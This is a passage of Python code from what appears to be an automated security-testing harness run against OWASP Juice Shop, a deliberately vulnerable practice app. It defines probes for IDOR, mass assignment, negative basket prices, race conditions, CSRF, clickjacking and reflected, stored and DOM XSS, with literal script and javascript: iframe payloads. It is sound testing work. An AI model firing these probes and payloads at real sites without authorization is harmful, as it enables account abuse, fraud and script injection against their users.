                    "interactive_sensitive_action": interactive,
                    "interaction": res.get("interaction"),
                    "frame_error_page": res.get("frame_error_page"),
                    "frame_url": res.get("frame_url"),
                    "screenshot_path": res.get("screenshot_path"),
                    "dom_path": res.get("dom_path"),
                    "frame_dom_path": res.get("frame_dom_path"),
                    "log_path": res.get("log_path"),
                },
                "control": {
                    "request_sanitized": request_sanitized("GET", route, None, {}),
                    "response_evidence": {
                        "status": 200,
                        "blocked": control_blocked,
                        "control_headers": {"X-Frame-Options": "DENY"},
                    },
                    "diff_explicito": (
                        f"target_framed={framed} control_blocked={control_blocked}"),
                },
                "identity_proof": self._whoami_proof(identity),
                "impacto": impact,
                "reproducao": (
                    f"iframe {target_url}; headers_missing={headers_missing}, "
                    f"framed={framed}, interactive={interactive}, "
                    f"control_blocked={control_blocked}"),
                "verdict": requested,
            }
            out = self._browser_result(
                route, method, identity, vi,
                f"browser_clickjacking headers_missing={headers_missing} "
                f"framed={framed} interactive={interactive} "
                f"control_blocked={control_blocked}")
            out["status"] = res.get("target_status", 200) or 200
            return self._persist_evidence(record, requested, out)

        return self._browser_blocked(route, method, identity,
                                     f"unsupported browser probe kind: {kind}")

    def _browser_blocked(self, route: str, method: str, identity: str,
                         reason: str) -> dict:
        from bb_finding import DifferentialProbe, confirm_differential
        vi = confirm_differential(DifferentialProbe(
            kind="compose", route=route, method=method, identity=identity,
            oracle_pos="browser oracle precondition", oracle_neg="blocked",
            impacto="blocked-por-policy", reproducao=reason,
            pos_status=None, neg_status=None))
        return {"endpoint": route, "method": method, "status": 0,
                "evidencia_sanitizada": reason,
                "provisional_finding": False, "verdict": "blocked",
                "oracle_pos": "", "oracle_neg": "", "identity": identity,
                "impacto": "blocked-por-policy", "differential": vi}

    def _browser_result(self, route: str, method: str, identity: str,
                       vi: dict, evidencia: str) -> dict:
        if route not in self.discovered_routes:
            self.discovered_routes.append(route)
        if route not in self.baseline:
            self.baseline[route] = {"status": 200, "bytes": 0}
        return {"endpoint": route, "method": method, "status": 200,
                "evidencia_sanitizada": evidencia,
                "provisional_finding": False,
                "finding_seed": {"classe": "A", "limite": "default"},
                "discovered_routes": self.discovered_routes,
                "verdict": vi["verdict"],
                "oracle_pos": vi["oracle_pos"],
                "oracle_neg": vi["oracle_neg"],
                "identity": vi["identidade"],
                "impacto": vi["impacto"],
                "differential": vi}

# ---------------------------------------------------------------- browser

import subprocess  # noqa: E402

CHROMIUM = "/usr/bin/chromium"


def browser_dom_snapshot(url: str, timeout: int = 30) -> str:
    """DOM snapshot via raw chromium headless --dump-dom.

    Playwright's Python driver is broken in this environment (missing
    node module /usr/share/nodejs/playwright/cli.js); raw chromium works.
    """
    cmd = [CHROMIUM, "--headless", "--no-sandbox",
           "--disable-dev-shm-usage", "--disable-gpu",
           "--virtual-time-budget=5000", "--dump-dom", url]
    proc = subprocess.run(cmd, capture_output=True, text=True,
                          timeout=timeout)
    return proc.stdout


def check_xss_in_dom(dom: str, payload: str = "<script>alert('run10')</script>") -> dict:
    """Oracle: payload present UNENCODED in DOM = reflected/stored XSS sink.

    pos: raw payload substring found; neg: payload appears HTML-encoded
    (&lt;script&gt;) or absent.
    """
    raw_hit = payload in dom
    encoded = "&lt;script&gt;" in dom or payload not in dom
    return {"raw_payload_in_dom": raw_hit,
            "encoded_or_absent": encoded,
            "verdict": "confirmed" if raw_hit and not encoded
            else "candidate" if raw_hit else "candidate"}


# ---------------------------------------------------------------- 2a scoreboard

def scoreboard_snapshot() -> dict:
    """GET /api/Challenges — MEASUREMENT only (never feeds hypothesis gen)."""
    req = urllib.request.Request(BASE + "/api/Challenges",
                                 headers={"Accept": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=15) as resp:
            data = json.loads(resp.read().decode())
    except Exception:
        return {"error": "unavailable"}
    challenges = (data.get("data") or data.get("challenges")
                  or (data if isinstance(data, list) else []))
    solved = {c["id"]: c.get("name") or c.get("key")
              for c in challenges if isinstance(c, dict) and c.get("solved")}
    return {"total": len(challenges), "solved_count": len(solved),
            "solved": solved}


# ---------------------------------------------------------------- 2g compose/anomaly

def browser_probe_actions(routes: list[str]) -> list[dict]:
    """Run 12: browser/XSS/CSRF/framing probes using real Chromium oracles."""
    search_route = "/#/search"
    return [
        {
            "route": search_route, "method": "GET", "identity": "A",
            "classe": "A", "limite": "default",
            "fonte": "engine-browser-xss-reflected",
            "premissa_do_autor": "query input executes script in the search view",
            "oracle_pos": "alert callback observed by the browser hook",
            "oracle_neg": "no dialog/callback in benign control query",
            "probe_minimo": "GET /#/search?q=<script>alert(marker)</script> in Chromium",
            "probe_kind": "browser_xss_reflected",
            "impacto": "reflected XSS if script execution is observed",
            "control": "same route with benign query",
        },
        {
            "route": "/#/administration", "method": "GET", "identity": "A",
            "classe": "A", "limite": "default",
            "fonte": "engine-browser-xss-stored",
            "premissa_do_autor": "a fresh test-owned feedback renders unencoded in the admin feedback table",
            "oracle_pos": "alert execution observed after the test-owned feedback is stored",
            "oracle_neg": "no execution before storing the payload feedback",
            "probe_minimo": "create fresh test-owned feedback with marker, then load /#/administration",
            "probe_kind": "browser_xss_stored",
            "impacto": "stored XSS if a fresh test-owned feedback executes",
            "control": "same page before storing the payload feedback",
        },
        {
            "route": search_route, "method": "GET", "identity": "A",
            "classe": "A", "limite": "default",
            "fonte": "engine-browser-xss-dom",
            "premissa_do_autor": "input reaches an Angular DOM sink in the search view",
            "oracle_pos": "alert callback observed by the browser hook",
            "oracle_neg": "no dialog/callback in benign control query",
            "probe_minimo": "GET /#/search?q=<iframe src=javascript:alert(marker)> in Chromium",
            "probe_kind": "browser_xss_dom",
            "impacto": "DOM XSS if script execution is observed",
            "control": "same route with benign query",
        },
        {
            "route": "/api/Addresss", "method": "POST", "identity": "A",
            "classe": "A", "limite": "default",
            "fonte": "engine-browser-csrf",
            "premissa_do_autor": "cross-origin HTML form can change test-owned state without CSRF token",
            "oracle_pos": "cross-origin form submission creates a new test-owned address",
            "oracle_neg": "state unchanged; Juice Shop auth uses localStorage not cookies",
            "probe_minimo": "cross-origin form POST /api/Addresss with victim browser session",
            "probe_kind": "browser_csrf",
            "impacto": "CSRF if cross-origin form changes victim state",
            "control": "before/after address list state comparison",
        },
        {
            "route": "/#/login", "method": "GET", "identity": "anon",
            "classe": "A", "limite": "default",
            "fonte": "engine-browser-clickjacking",
            "premissa_do_autor": "login page accepts real interaction when framed cross-origin",
            "oracle_pos": "frame renders password/submit and accepts non-destructive input",
            "oracle_neg": "X-Frame-Options/CSP blocks framing and DENY control is blocked",
            "probe_minimo": "embed /#/login in a cross-origin iframe and type a canary email",
            "probe_kind": "browser_clickjacking",
            "impacto": "UI redress if a sensitive action is interactive in a foreign frame",
            "control": "local DENY-framed negative control page",
        },
    ]


def engine_probe_actions(routes: list[str], test_owned: dict) -> list[dict]:
    """FASE 2b/2d/2f: concrete probe actions with oracles and identities.

    Run 10: each probe now carries a negative control (same operation
    without the class condition) so confirm_differential can classify
    confirmed vs candidate. Public-by-design surfaces (catalog, hints,
    challenges, quantitys, security questions, memories) get candidate
    oracles, never confirmed without a differential observable.
    """
    actions = []
    # BOLA/IDOR differential: same object, two identities, plus anon control.
    for kind, route in (("address", "/api/Addresss"),
                        ("basket", "/api/BasketItems"),
                        ("user", "/api/Users"),
                        ("card", "/api/Cards"),
                        ("feedback", "/api/Feedbacks")):
        for identity in ("A", "B", "anon"):
            actions.append({
                "route": route, "method": "GET", "identity": identity,
                "classe": "A", "limite": "default", "fonte": "engine-bola",
                "premissa_do_autor": f"{kind} object is scoped per user",
                "oracle_pos": "200 with owner field matching identity",
                "oracle_neg": "401/403 or empty for non-owner",
                "probe_minimo": f"GET {route} as {identity}",
                "probe_kind": "bola",
                "impacto": "cross-user object read if confirmed",
                "control": "anon" if identity != "anon" else "A",
            })
    # Mass assignment on test-owned user object.
    actions.append({
        "route": "/api/Users", "method": "POST", "identity": "A",
        "classe": "A", "limite": "boundary", "fonte": "engine-mass-assignment",
        "premissa_do_autor": "user object accepts privileged fields",
        "oracle_pos": "201 and whoami/profile shows elevated role",
        "oracle_neg": "role fields ignored (default customer role)",
        "probe_minimo": "POST /api/Users with role/admin/deluxeToken fields",
        "probe_kind": "mass_assignment",
        "impacto": "privilege escalation if role accepted",
        "control": "POST /api/Users without privileged fields",
    })
    # Business logic: negative quantity/price on basket.
    actions.append({
        "route": "/api/BasketItems", "method": "POST", "identity": "A",
        "classe": "A", "limite": "negative", "fonte": "engine-business-logic",
        "premissa_do_autor": "basket quantity accepts negative values",
        "oracle_pos": "201 with negative quantity persisted",
        "oracle_neg": "400/validation error on negative quantity",
        "probe_minimo": "POST /api/BasketItems quantity=-1 price=-999",
        "probe_kind": "business_logic",
        "impacto": "price/quantity manipulation if accepted",
        "control": "POST /api/BasketItems quantity=1 price=positive",
    })
    # Safe XSS payload probe (non-destructive, oracle = reflection).
    actions.append({
        "route": "/api/Feedbacks", "method": "POST", "identity": "A",
        "classe": "A", "limite": "default", "fonte": "engine-payload-xss",
        "premissa_do_autor": "feedback comment reflects without encoding",
        "oracle_pos": "201 and stored comment contains raw <script>",
        "oracle_neg": "comment stored sanitized/encoded",
        "probe_minimo": "POST /api/Feedbacks with <script>alert(1)</script>",
        "probe_kind": "xss",
        "impacto": "stored XSS if unencoded reflection",
        "control": "POST /api/Feedbacks with plain text comment",
    })
    # Authenticated sensitive-data exposure.
    for route in ("/api/Users", "/rest/admin", "/api/Complaints",
                  "/api/SecurityQuestions", "/rest/memories"):
        actions.append({
            "route": route, "method": "GET", "identity": "A",
            "classe": "A", "limite": "default", "fonte": "engine-sensitive-data",
            "premissa_do_autor": f"{route} exposes data beyond role need",
            "oracle_pos": "200 with user/admin data for a customer role",
            "oracle_neg": "401/403 or role-appropriate subset only",
            "probe_minimo": f"GET {route} authenticated as A",
            "probe_kind": "sensitive_data",
            "impacto": "data exposure beyond role if confirmed",
            "control": "anon",
        })
    # Compose: pair two benign observations into a composed probe.
    if len(routes) >= 2:
        actions.append({
            "route": routes[0], "method": "GET", "identity": "A",
            "classe": "A", "limite": "default", "fonte": "engine-compose",
            "premissa_do_autor": f"{routes[0]} and {routes[1]} share data surface",
            "oracle_pos": "mutation on one surface readable on the other",
            "oracle_neg": "surfaces respond independently",
            "probe_minimo": f"GET {routes[0]} -> POST -> GET {routes[1]}",
            "probe_kind": "compose",
            "impacto": "cross-surface state leak if confirmed",
            "control": "single-surface read",
        })
    # Anomaly: baseline deviation probe (status/size drift).
    actions.append({
        "route": routes[0] if routes else "/api/Products",
        "method": "GET", "identity": "A",
        "classe": "A", "limite": "default", "fonte": "engine-anomaly",
        "premissa_do_autor": "endpoint behaviour drifts from baseline",
        "oracle_pos": "status/size differs from recorded baseline",
        "oracle_neg": "baseline stable across probes",
        "probe_minimo": f"GET {routes[0] if routes else '/api/Products'} vs baseline",
        "probe_kind": "anomaly",
        "impacto": "behavioural anomaly signal",
        "control": "baseline observation",
    })
    # Race/TOCTOU: concurrent single-use ops on test-owned object.
    actions.append({
        "route": "/api/BasketItems", "method": "POST", "identity": "A",
        "classe": "A", "limite": "default", "fonte": "engine-race",
        "premissa_do_autor": "basket item creation is not atomic",
        "oracle_pos": "multiple concurrent POSTs all accepted (2xx)",
        "oracle_neg": "sequential single-use accepted once",
        "probe_minimo": "3 concurrent POST /api/BasketItems same payload",
        "probe_kind": "race",
        "impacto": "duplicate state if race accepted",
        "control": "sequential POST same payload",
    })
    # Run 11 FASE 2: browser/XSS/CSRF sources join the engine queue.
    actions.extend(browser_probe_actions(routes))
    return actions


def compose_hypothesis(obs_a: dict, obs_b: dict) -> dict:
    """Compose two benign observations into one testable hypothesis."""
    return {
        "premissa_do_autor": (
            f"{obs_a['endpoint']} e {obs_b['endpoint']} compartilham a mesma "
            "superfície de dados; uma mutação em uma pode violar a invariante "
            "da outra"),
        "raciocinio": (
            "Duas observações benignas mostram superfícies relacionadas "
            "(mesma família de recurso). A composição testa se a invariante "
            "de uma se sustenta quando a outra muda de estado."),
        "fonte": "composicao",
        "oracle_pos": "mutação em uma superfície altera resposta legível na outra",
        "oracle_neg": "cada superfície responde independentemente, sem efeito cruzado",
        "impacto": 3,
        "probe_minimo": f"GET {obs_a['endpoint']} -> POST mutating -> GET {obs_b['endpoint']}",
    }


def detect_anomaly(route: str, status: int, body_len: int,
                   baseline: dict[str, dict]) -> str | None:
    """Deviation detector: return anomaly label if observation drifts."""
    base = baseline.get(route)
    if base is None:
        return None
    if base["status"] != status:
        return f"status drift {base['status']}->{status}"
    if abs(base["bytes"] - body_len) > max(200, base["bytes"] * 0.5):
        return f"size drift {base['bytes']}->{body_len}"
    return None


# ---------------------------------------------------------------- main run

def main() -> int:
    STATE.mkdir(parents=True, exist_ok=True)
    executor = AuthExecutor(state_dir=STATE)
    ok_a = executor.login("A")
    ok_b = executor.login("B")

    # Provision test-owned objects (mutations only touch these).
    addr_id = executor.provision("Addresss", {
        "country": "BR", "city": "RunCity", "comment": "Run8 test-owned canary",
        "lastname": "Canary", "firstname": "Run8",
        "homePhone": "11999990000", "mobilePhone": "11999990001"})
    basket_id = executor.provision("BasketItems", {
        "ProductId": 1, "quantity": 2})

    # Seed world: real routes discovered from the bundle (run 5) + auth hints.
    routes = json.loads(Path("/tmp/opencode/routes5.json").read_text())
    world = {
        "run_id": "run8-real",
        "iteration": 0, "requests_used": 0, "cost_usd": 0.0,
        "started_at": None, "routes": routes, "observations": [],
        "findings": [], "saturated": False, "stop_reason": None,
        "test_owned": {"address": addr_id, "basket": basket_id},
        "engine_actions": engine_probe_actions(routes, {"address": addr_id, "basket": basket_id}),
    }
    (STATE / "world.json").write_text(json.dumps(world, indent=2))
    for f in ("observations.jsonl", "findings.jsonl", "hypotheses.jsonl",
              "g-sources.json", "rag-local.jsonl"):
        p = STATE / f
        if p.exists():
            p.unlink()

    before = scoreboard_snapshot()
    print(json.dumps({"login": {"A": ok_a, "B": ok_b},
                      "test_owned": world["test_owned"],
                      "scoreboard_before": {k: before[k] for k in
                                            ("total", "solved_count") if k in before}},
                     indent=2))

    t0 = time.time()
    summary = run_loop(
        STATE, "run8-real",
        budget_requests=600, budget_seconds=1800, budget_cost_usd=2.0,
        mode="BB", max_iterations=400, executor=executor, seed=8,
        llm_mode=False)  # rule mode for the main run (LLM accepted separately)
    elapsed = time.time() - t0

    after = scoreboard_snapshot()
    result = {
        "summary": summary,
        "elapsed_s": round(elapsed, 1),
        "fetches_deliberados": executor.fetches_deliberados,
        "login": {"A": ok_a, "B": ok_b},
        "test_owned": world["test_owned"],
        "scoreboard_before": {k: before.get(k) for k in ("total", "solved_count")},
        "scoreboard_after": {k: after.get(k) for k in ("total", "solved_count")},
        "newly_solved": (
            {str(k): v for k, v in after.get("solved", {}).items()
             if k not in before.get("solved", {})} if "solved" in after and "solved" in before else {}),
        "baseline_endpoints": executor.baseline,
    }
    out = STATE / "run8-summary.json"
    out.write_text(json.dumps(result, indent=2))
    out.chmod(0o600)
    print(json.dumps(result, indent=2, default=str))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
